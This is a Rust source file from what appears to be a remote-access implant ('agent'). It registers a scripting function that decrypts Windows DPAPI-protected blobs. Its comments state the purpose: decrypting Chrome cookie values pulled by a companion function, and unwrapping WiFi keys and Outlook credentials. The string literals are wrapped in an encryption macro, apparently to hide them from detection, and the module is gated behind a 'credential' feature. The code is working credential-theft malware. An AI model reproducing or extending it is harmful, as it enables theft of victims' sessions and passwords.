// src/agent/scripting/dpapi.rs
use rhai::Engine;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── dep-cred-native gate ────────────────────────────────────────────────
// Feature ON: the real DPAPI impl below. Feature OFF (skeleton): the same
// name registered as a DEP_MISSING stub (dep id "credpack"), so scripts
// fail at call time, never at load.

/// Register the DPAPI group on `engine`: the real natives when the group
/// is compiled in (feature `dep-cred-native`), otherwise DEP_MISSING
/// stubs .
pub fn register(engine: &mut Engine) {
    #[cfg(feature = "dep-cred-native")]
    if super::depstub::group_active(super::depstub::GROUP_CRED) {
        return register_real(engine);
    }
    register_stub(engine);
}

/// The real natives. Only compiled with the dep-cred-native feature
/// .
#[cfg(feature = "dep-cred-native")]
pub fn register_real(engine: &mut Engine) {
    // Decrypt a DPAPI-protected blob (Windows only).
    //
    // blob_hex - hex-encoded ciphertext (the pb/cb pair from CryptProtectData)
    // entropy_hex - optional hex-encoded entropy; pass "" when none was used
    //
    // Returns hex-encoded plaintext on success.
    // Use this after internal_chrome_cookies to decrypt the encrypted_value field,
    // or to unwrap WiFi PSKs, Outlook credentials, and similar DPAPI-protected material.
    engine.register_fn(&aes_str!("internal_dpapi_decrypt"), |blob_hex: &str, entropy_hex: &str| -> String {
        #[cfg(target_os = "windows")]
        {
            let mut data = match hex::decode(blob_hex) {
                Ok(d)  => d,
                Err(e) => return format!("{}{}", aes_str!("Error: "), e),
            };
            let mut entropy = if !entropy_hex.is_empty() {
                match hex::decode(entropy_hex) {
                    Ok(d)  => d,
                    Err(e) => return format!("{}{}", aes_str!("Error: "), e),
                }
            } else {
                Vec::new()
            };
            unsafe {
                use super::win_ffi::win_ext::*;
                let blob_in = DataBlob { cb: data.len() as DWORD, pb: data.as_mut_ptr() };
                let entropy_blob = if entropy.is_empty() { None } else {
                    Some(DataBlob { cb: entropy.len() as DWORD, pb: entropy.as_mut_ptr() })
                };
                let mut blob_out = DataBlob { cb: 0, pb: std::ptr::null_mut() };
                let ok = CryptUnprotectData(
                    &blob_in,
                    std::ptr::null_mut(),
                    entropy_blob.as_ref()
                        .map(|b| b as *const DataBlob)
                        .unwrap_or(std::ptr::null()),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    0,
                    &mut blob_out,
                );
                if ok == 0 {
                    return format!("{}{})", aes_str!("Error: CryptUnprotectData failed ("), GetLastError());
                }
                // Never hand from_raw_parts a null/garbage buffer: a success
                // return with a null out-buffer (resolvable only through a
                // misresolved forwarder) would AV here and kill the agent.
                let plaintext = match super::crednative::read_blob(blob_out.pb, blob_out.cb) {
                    Ok(pt)  => pt,
                    Err(e)  => return e,
                };
                if !blob_out.pb.is_null() {
                    LocalFree(blob_out.pb as *mut std::ffi::c_void);
                }
                hex::encode(plaintext)
            }
        }
        #[cfg(not(target_os = "windows"))]
        aes_str!("Error: DPAPI is Windows only")
    });
}

/// Skeleton stubs: every gated name returns DEP_MISSING:credpack.
fn register_stub(engine: &mut Engine) {
    super::depstub::register_dep_stub(engine, super::depstub::DEP_CREDPACK, &aes_str!("internal_dpapi_decrypt"));
}